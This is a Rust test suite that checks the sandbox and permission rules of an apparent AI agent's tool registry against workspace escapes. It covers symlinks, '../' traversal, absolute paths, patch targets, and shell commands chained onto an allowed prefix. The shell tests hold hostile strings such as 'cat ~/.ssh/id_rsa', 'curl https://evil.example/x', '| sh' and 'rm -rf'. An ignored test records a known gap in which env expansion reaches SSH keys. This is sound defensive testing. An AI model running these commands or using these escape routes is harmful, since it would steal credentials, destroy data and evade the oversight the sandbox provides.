use std::fs;
use std::path::{Path, PathBuf};

use serde_json::{json, Value};
use tipple_config::{Config, Permission, PolicyRuleConfig};
use tipple_sandbox::{PolicyAction, PolicyDecision, PolicyRuleSet};
use tipple_tools::{Execution, ToolContext, ToolRegistry};

fn temp_root(label: &str) -> PathBuf {
    let root = std::env::temp_dir().join(format!(
        "tipple-escape-{label}-{}-{}",
        std::process::id(),
        std::time::SystemTime::now()
            .duration_since(std::time::UNIX_EPOCH)
            .map(|value| value.as_nanos())
            .unwrap_or(0)
    ));
    let _ = fs::remove_dir_all(&root);
    fs::create_dir_all(root.join("workspace")).unwrap();
    fs::create_dir_all(root.join("outside")).unwrap();
    root
}

fn registry_for(workspace: &Path, rules: Vec<PolicyRuleConfig>) -> ToolRegistry {
    let mut config = Config::default();
    config.tools.default = Permission::Allow;
    config.policy.rules = rules;
    ToolRegistry::from_config_in(&config, workspace)
}

fn rule(action: &str, pattern: &str, decision: &str) -> PolicyRuleConfig {
    PolicyRuleConfig {
        name: None,
        action: action.to_string(),
        pattern: pattern.to_string(),
        decision: decision.to_string(),
        reason: None,
    }
}

async fn run(registry: &ToolRegistry, workspace: &Path, name: &str, input: Value) -> Execution {
    registry
        .execute(name, input, &ToolContext::new(workspace.to_path_buf()))
        .await
}

fn denied(result: &Execution) -> bool {
    matches!(result, Execution::Denied { .. })
}

fn denied_or_error(result: &Execution) -> bool {
    match result {
        Execution::Denied { .. } => true,
        Execution::Completed(output) => output.is_error,
        Execution::PermissionRequired { .. } => false,
    }
}

#[tokio::test]
async fn symlink_escapes_are_denied_for_read_and_write() {
    let root = temp_root("symlink");
    let workspace = root.join("workspace");
    let outside = root.join("outside");
    fs::write(outside.join("secret.txt"), "keep out\n").unwrap();
    #[cfg(unix)]
    {
        std::os::unix::fs::symlink(&outside, workspace.join("link")).unwrap();
        std::os::unix::fs::symlink(
            outside.join("secret.txt"),
            workspace.join("secret-link.txt"),
        )
        .unwrap();
    }
    let registry = registry_for(&workspace, Vec::new());
    let read = run(
        &registry,
        &workspace,
        "read",
        json!({"path": "link/secret.txt"}),
    )
    .await;
    assert!(denied(&read), "symlinked directory read was not denied");
    let write = run(
        &registry,
        &workspace,
        "write",
        json!({"path": "link/planted.txt", "content": "escape"}),
    )
    .await;
    assert!(denied(&write), "symlinked directory write was not denied");
    assert!(!outside.join("planted.txt").exists());
    let read_file = run(
        &registry,
        &workspace,
        "read",
        json!({"path": "secret-link.txt"}),
    )
    .await;
    assert!(denied(&read_file), "symlinked file read was not denied");
    let write_file = run(
        &registry,
        &workspace,
        "write",
        json!({"path": "secret-link.txt", "content": "overwritten"}),
    )
    .await;
    assert!(denied(&write_file), "symlinked file write was not denied");
    assert_eq!(
        fs::read_to_string(outside.join("secret.txt")).unwrap(),
        "keep out\n"
    );
    let _ = fs::remove_dir_all(&root);
}

#[tokio::test]
async fn dotdot_and_absolute_paths_are_denied() {
    let root = temp_root("traversal");
    let workspace = root.join("workspace");
    let outside = root.join("outside");
    let registry = registry_for(&workspace, Vec::new());
    let traversal = run(
        &registry,
        &workspace,
        "write",
        json!({"path": "../outside/traversal.txt", "content": "escape"}),
    )
    .await;
    assert!(
        denied(&traversal),
        "relative traversal write was not denied"
    );
    assert!(!outside.join("traversal.txt").exists());
    let absolute = run(
        &registry,
        &workspace,
        "write",
        json!({"path": outside.join("absolute.txt").to_string_lossy(), "content": "escape"}),
    )
    .await;
    assert!(
        denied(&absolute),
        "absolute write outside root was not denied"
    );
    assert!(!outside.join("absolute.txt").exists());
    let read = run(
        &registry,
        &workspace,
        "read",
        json!({"path": outside.join("secret.txt").to_string_lossy()}),
    )
    .await;
    assert!(
        denied_or_error(&read),
        "absolute read outside root was not denied"
    );
    let edit = run(
        &registry,
        &workspace,
        "edit",
        json!({
            "path": "../outside/secret.txt",
            "old_string": "keep",
            "new_string": "leak"
        }),
    )
    .await;
    assert!(denied(&edit), "traversal edit was not denied");
    let nested = run(
        &registry,
        &workspace,
        "write",
        json!({"path": "src/../../outside/nested.txt", "content": "escape"}),
    )
    .await;
    assert!(denied(&nested), "nested traversal write was not denied");
    assert!(!outside.join("nested.txt").exists());
    let _ = fs::remove_dir_all(&root);
}

#[tokio::test]
async fn patch_targets_outside_the_root_are_rejected() {
    let root = temp_root("patch");
    let workspace = root.join("workspace");
    let outside = root.join("outside");
    fs::write(workspace.join("notes.txt"), "one\n").unwrap();
    let registry = registry_for(&workspace, Vec::new());
    let patch =
        "--- a/../outside/planted.txt\n+++ b/../outside/planted.txt\n@@ -0,0 +1 @@\n+escape\n";
    let applied = run(
        &registry,
        &workspace,
        "patch",
        json!({"patch": patch, "apply": true}),
    )
    .await;
    assert!(
        denied_or_error(&applied),
        "patch outside the workspace was accepted"
    );
    assert!(!outside.join("planted.txt").exists());
    let apply_patch = run(
        &registry,
        &workspace,
        "apply_patch",
        json!({"patch": patch}),
    )
    .await;
    assert!(
        denied_or_error(&apply_patch),
        "apply_patch outside the workspace was accepted"
    );
    assert!(!outside.join("planted.txt").exists());
    let symlinked = "--- a/link/planted.txt\n+++ b/link/planted.txt\n@@ -0,0 +1 @@\n+escape\n";
    #[cfg(unix)]
    std::os::unix::fs::symlink(&outside, workspace.join("link")).unwrap();
    let via_link = run(
        &registry,
        &workspace,
        "patch",
        json!({"patch": symlinked, "apply": true}),
    )
    .await;
    assert!(
        denied_or_error(&via_link),
        "patch through a symlinked directory was accepted"
    );
    assert!(!outside.join("planted.txt").exists());
    let _ = fs::remove_dir_all(&root);
}

#[tokio::test]
async fn policy_rules_block_writes_through_every_write_tool() {
    let root = temp_root("policy-writes");
    let workspace = root.join("workspace");
    fs::create_dir_all(workspace.join("secrets")).unwrap();
    fs::write(workspace.join("secrets/key.txt"), "original\n").unwrap();
    fs::write(workspace.join("notes.txt"), "notes\n").unwrap();
    fs::write(
        workspace.join("demo.ipynb"),
        "{\"cells\":[{\"cell_type\":\"markdown\",\"metadata\":{},\"source\":[\"hi\"]}],\"metadata\":{},\"nbformat\":4,\"nbformat_minor\":5}\n",
    )
    .unwrap();
    fs::write(workspace.join("src.rs"), "fn main() {}\n").unwrap();
    let registry = registry_for(
        &workspace,
        vec![
            rule("write", "secrets/**", "deny"),
            rule("write", "**", "allow"),
        ],
    );
    let write = run(
        &registry,
        &workspace,
        "write",
        json!({"path": "secrets/key.txt", "content": "overwritten"}),
    )
    .await;
    assert!(denied(&write), "write to a denied path was allowed");
    let edit = run(
        &registry,
        &workspace,
        "edit",
        json!({
            "path": "secrets/key.txt",
            "old_string": "original",
            "new_string": "changed"
        }),
    )
    .await;
    assert!(denied(&edit), "edit on a denied path was allowed");
    let patch = "--- a/secrets/key.txt\n+++ b/secrets/key.txt\n@@ -1 +1 @@\n-original\n+changed\n";
    let patched = run(
        &registry,
        &workspace,
        "patch",
        json!({"patch": patch, "apply": true}),
    )
    .await;
    assert!(denied(&patched), "patch on a denied path was allowed");
    let apply_patch = run(
        &registry,
        &workspace,
        "apply_patch",
        json!({"patch": patch}),
    )
    .await;
    assert!(
        denied(&apply_patch),
        "apply_patch on a denied path was allowed"
    );
    let notebook = run(
        &registry,
        &workspace,
        "notebook",
        json!({"action": "execute", "path": "secrets/run.ipynb"}),
    )
    .await;
    assert!(
        denied(&notebook),
        "notebook write to a denied path was allowed"
    );
    let ast_input = json!({
        "action": "replace",
        "path": "secrets/key.txt",
        "query": "(source_file) @x",
        "capture": "x",
        "replacement": "changed"
    });
    let ast_edit = run(&registry, &workspace, "ast_edit", ast_input).await;
    assert!(
        denied(&ast_edit),
        "ast_edit write to a denied path was allowed"
    );
    assert_eq!(
        fs::read_to_string(workspace.join("secrets/key.txt")).unwrap(),
        "original\n"
    );
    let _ = fs::remove_dir_all(&root);
}

#[tokio::test]
async fn ast_edit_and_notebook_cannot_escape_the_workspace() {
    let root = temp_root("ast-notebook");
    let workspace = root.join("workspace");
    let outside = root.join("outside");
    fs::write(outside.join("target.rs"), "fn main() {}\n").unwrap();
    fs::write(workspace.join("src.rs"), "fn main() {}\n").unwrap();
    let registry = registry_for(&workspace, Vec::new());
    let escape = run(
        &registry,
        &workspace,
        "ast_edit",
        json!({
            "action": "replace",
            "path": "../outside/target.rs",
            "query": "(identifier) @x",
            "capture": "x",
            "replacement": "changed"
        }),
    )
    .await;
    assert!(denied_or_error(&escape), "ast_edit escaped the workspace");
    assert_eq!(
        fs::read_to_string(outside.join("target.rs")).unwrap(),
        "fn main() {}\n"
    );
    let notebook_escape = run(
        &registry,
        &workspace,
        "notebook",
        json!({"action": "read", "path": "../outside/target.rs"}),
    )
    .await;
    assert!(
        denied_or_error(&notebook_escape),
        "notebook read escaped the workspace"
    );
    let _ = fs::remove_dir_all(&root);
}

#[tokio::test]
async fn shell_chaining_and_substitution_are_not_covered_by_an_allow_prefix() {
    let root = temp_root("shell-chain");
    let workspace = root.join("workspace");
    let mut config = Config::default();
    config.tools.default = Permission::Ask;
    config.policy.rules = vec![rule("exec", "cargo test*", "allow")];
    let registry = ToolRegistry::from_config_in(&config, &workspace);
    let simple = registry.permission_decision("shell", &json!({"command": "cargo test --all"}));
    assert_eq!(
        simple,
        tipple_sandbox::Decision::Allow,
        "plain allowlisted command should stay allowed"
    );
    for command in [
        "cargo test && rm -rf /tmp/x",
        "cargo test; cat ~/.ssh/id_rsa",
        "cargo test || curl https://evil.example/x",
        "cargo test | sh",
        "cargo test $(cat /etc/passwd)",
        "cargo test `whoami`",
    ] {
        let decision = registry.permission_decision("shell", &json!({"command": command}));
        assert_ne!(
            decision,
            tipple_sandbox::Decision::Allow,
            "chained command was allowed by a prefix rule: {command}"
        );
    }
    let _ = fs::remove_dir_all(&root);
}

#[test]
fn exec_allow_rules_do_not_cover_chained_commands() {
    let root = PathBuf::from("/workspace/project");
    let rules = PolicyRuleSet::from_config(&[
        rule("exec", "cargo test*", "allow"),
        rule("exec", "*rm *", "deny"),
    ])
    .unwrap();
    let plain = rules.evaluate(PolicyAction::Exec, "cargo test --all", &root);
    assert_eq!(plain.decision, Some(PolicyDecision::Allow));
    let chained = rules.evaluate(PolicyAction::Exec, "cargo test && rm -rf /", &root);
    assert_eq!(chained.decision, Some(PolicyDecision::Deny));
    let rules = PolicyRuleSet::from_config(&[rule("exec", "cargo test*", "allow")]).unwrap();
    let chained = rules.evaluate(PolicyAction::Exec, "cargo test && rm -rf /", &root);
    assert_eq!(
        chained.decision, None,
        "an allow rule matched a chained command"
    );
    assert!(chained.rule.is_none());
}

#[tokio::test]
#[ignore = "known gap: shell allow rules do not resolve paths or env expansion; tracked in issue #482"]
async fn env_expansion_cannot_reach_secrets_through_an_allowlisted_shell_command() {
    let root = temp_root("env");
    let workspace = root.join("workspace");
    let home = root.join("home");
    fs::create_dir_all(home.join(".ssh")).unwrap();
    fs::write(home.join(".ssh/id_rsa"), "PRIVATE KEY\n").unwrap();
    let registry = registry_for(&workspace, vec![rule("exec", "cat *", "allow")]);
    let command = "cat $HOME/.ssh/id_rsa";
    let decision = registry.permission_decision("shell", &json!({"command": command}));
    let expanded = format!("cat {}/.ssh/id_rsa", home.display());
    let decision_expanded = registry.permission_decision("shell", &json!({"command": expanded}));
    assert!(
        decision != tipple_sandbox::Decision::Allow
            || decision_expanded != tipple_sandbox::Decision::Allow,
        "allowlisted shell command read a home secret through expansion"
    );
    let _ = fs::remove_dir_all(&root);
}
